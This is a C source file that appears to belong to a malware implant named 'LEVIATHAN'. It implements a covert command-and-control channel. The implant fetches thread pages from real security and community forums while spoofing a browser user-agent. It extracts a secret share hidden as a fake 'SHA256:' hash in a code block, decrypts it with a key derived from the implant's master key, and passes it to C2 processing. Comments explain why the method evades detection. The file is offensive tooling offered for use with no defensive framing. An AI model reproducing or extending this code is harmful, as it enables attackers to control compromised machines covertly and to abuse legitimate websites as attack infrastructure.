/*
 * LEVIATHAN — DARKNET FORUM MIRROR C2 CHANNEL
 *
 * Uses clearnet mirrors of darknet forums as C2 dead drops.
 * Many darknet forums have clearnet mirrors or clearnet
 * discussion boards that mirror content.
 *
 * The operator posts a thread with the SSS share embedded in
 * the post body, disguised as a "hash dump" or "leak checksum."
 *
 * Why it works:
 *   - Forum traffic is ubiquitous and varied
 *   - Post bodies support BBCode/Markdown — flexible encoding
 *   - Thread titles are searchable via clearnet search engines
 *   - Multiple forum mirrors = redundancy
 *   - Registration is often not required to read threads
 *
 * Forums (all clearnet HTTPS — these are NOT darknet links):
 *   - 0x00sec.org (security research community)
 *   - lobste.rs (computing community)
 *   - hackthebox.eu/forum (CTF community)
 *   - raidforums mirrors (clearnet archives)
 *   - nulled.to (general community)
 *
 * Steganographic method: BBCode code block encoding
 *   The operator posts:
 *     [code]
 *     SHA256: a7f3b2c1d4e5f6a7b8c9d0e1f2a3b4c5...
 *     [/code]
 *   The hex after "SHA256:" contains the SSS share.
 */

#include "c2_puremath.h"
#include <ctype.h>

typedef struct {
    const wchar_t *host;
    const wchar_t *path;  /* thread URL */
} ForumSite;

static const ForumSite forum_sites[] = {
    { L"0x00sec.org",
      L"/t/THREAD_ID" },
    { L"lobste.rs",
      L"/s/THREAD_ID" },
    { L"forum.hackthebox.eu",
      L"/t/THREAD_ID" },
    { L"www.exploit-db.com",
      L"/papers/THREAD_ID" },
    { L"packetstormsecurity.net",
      L"/files/THREAD_ID" }
};
#define FORUM_COUNT (sizeof(forum_sites) / sizeof(forum_sites[0]))

/* ═══════ SHA256 Field Extraction ═══════ */

static u32 extract_sha256_hex(const u8 *data, u32 len, u8 *out, u32 out_max) {
    const char needle[] = "SHA256:";
    u32 i = 0;
    u32 out_pos = 0;

    while (i + 7 < len) {
        if (tolower(data[i]) == 's' && tolower(data[i+1]) == 'h' &&
            tolower(data[i+2]) == 'a' && data[i+3] == '2' &&
            data[i+4] == '5' && data[i+5] == '6' && data[i+6] == ':') {
            i += 7;

            while (i < len && (data[i] == ' ' || data[i] == '\t')) i++;

            u8 hi = 0;
            int have_hi = 0;
            while (i < len && out_pos < out_max) {
                u8 c = data[i];
                if (c == '"' || c == '<' || c == '[' || c == '\n' ||
                    c == '\r' || c == ',' || c == '}') break;
                i++;

                u8 val;
                if (c >= '0' && c <= '9') val = c - '0';
                else if (c >= 'a' && c <= 'f') val = c - 'a' + 10;
                else if (c >= 'A' && c <= 'F') val = c - 'A' + 10;
                else continue;

                if (!have_hi) { hi = val; have_hi = 1; }
                else { out[out_pos++] = (hi << 4) | val; have_hi = 0; }
            }
            break;
        }
        i++;
    }

    return out_pos;
}

/* ═══════ Forum Fetch ═══════ */

void c2_forum_fetch(void) {
    u32 forum_idx = (u32)(g_state.tick_count % FORUM_COUNT);
    const ForumSite *forum = &forum_sites[forum_idx];

    u8 response[C2_MAX_PAYLOAD];
    u32 resp_len = pm_http_get(forum->host, forum->path,
                               L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                               L"AppleWebKit/537.36 (KHTML, like Gecko) "
                               L"Chrome/120.0.0.0 Safari/537.36",
                               response, sizeof(response));

    if (resp_len == 0) return;

    u8 raw_share[256];
    u32 share_len = extract_sha256_hex(response, resp_len,
                                       raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_FORUM;
    static const u8 forum_id = (u8)CH_FORUM;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           &forum_id, 1, ch_key, 32);

    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    c2_sss_process_share((u8)CH_FORUM, raw_share, share_len);

    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
}
